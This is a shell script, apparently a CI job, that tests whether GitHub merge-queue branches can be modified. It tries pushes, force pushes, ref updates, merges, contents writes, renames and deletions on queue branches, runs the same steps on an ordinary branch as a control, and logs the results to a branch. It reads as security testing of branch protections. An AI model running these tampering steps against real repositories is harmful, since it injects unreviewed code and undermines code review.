exec > "$RUNNER_TEMP/out.txt" 2>&1
set +e
R="$GITHUB_REPOSITORY"; A="gh-readonly-queue/p/queue1/pr-17-6cabdf79ea7deb9be18f2fa2e0ea6faa53c4f92e"; B="gh-readonly-queue/p/queue1/pr-18-10c93da038b958aa2b8e892369501217938c37c0"
git ls-remote origin "refs/heads/gh-readonly-queue/*"
git fetch -q origin "$A"; git checkout -q -B inj FETCH_HEAD; mkdir -p docs; echo "unreviewed cbe7d69c13ca" > docs/k2inj.txt; git add -A; git commit -qm "Injected"
H=$(git rev-parse HEAD); git push -q --force origin HEAD:refs/heads/k2inj; echo "CONTROL ordinary branch push $?"
echo "== git push on A"; git push origin "HEAD:refs/heads/$A"
echo "== git force push on A"; git push --force origin "origin/k2evil:refs/heads/$A"
echo "== REST update ref A"; gh api -X PATCH "repos/$R/git/refs/heads/$A" -f sha=$H -F force=true
echo "== REST merge into A"; gh api -X POST "repos/$R/merges" -f base="$A" -f head=k2evil
echo "== REST contents on A"; gh api -X PUT "repos/$R/contents/docs/k2c2.txt" -f message=x -f content=eAo= -f branch="$A"
echo "== REST rename A"; gh api -X POST "repos/$R/branches/$(printf %s "$A" | sed 's#/#%2F#g')/rename" -f new_name=k2stolen
echo "== git delete B"; git push origin ":refs/heads/$B"
echo "== REST delete B"; gh api -X DELETE "repos/$R/git/refs/heads/$B"; echo "exit $?"
echo "== REST create B"; gh api -X POST "repos/$R/git/refs" -f ref="refs/heads/$B" -f sha=$H
echo "== CONTROL on ordinary branch: update, merge, contents, delete"
gh api -X POST "repos/$R/git/refs" -f ref=refs/heads/k2ctl -f sha=$H --jq .ref
gh api -X POST "repos/$R/merges" -f base=k2ctl -f head=k2evil --jq .sha
gh api -X PATCH "repos/$R/git/refs/heads/k2ctl" -f sha=$H -F force=true --jq .object.sha
gh api -X DELETE "repos/$R/git/refs/heads/k2ctl"; echo "exit $?"
echo "== refs after"; git ls-remote origin "refs/heads/gh-readonly-queue/*" refs/heads/p/queue1
git checkout -q --orphan res; git rm -rqf . ; cp "$RUNNER_TEMP/out.txt" result.txt; git add result.txt; git commit -qm "Result"; git push -q origin HEAD:refs/heads/k2res3
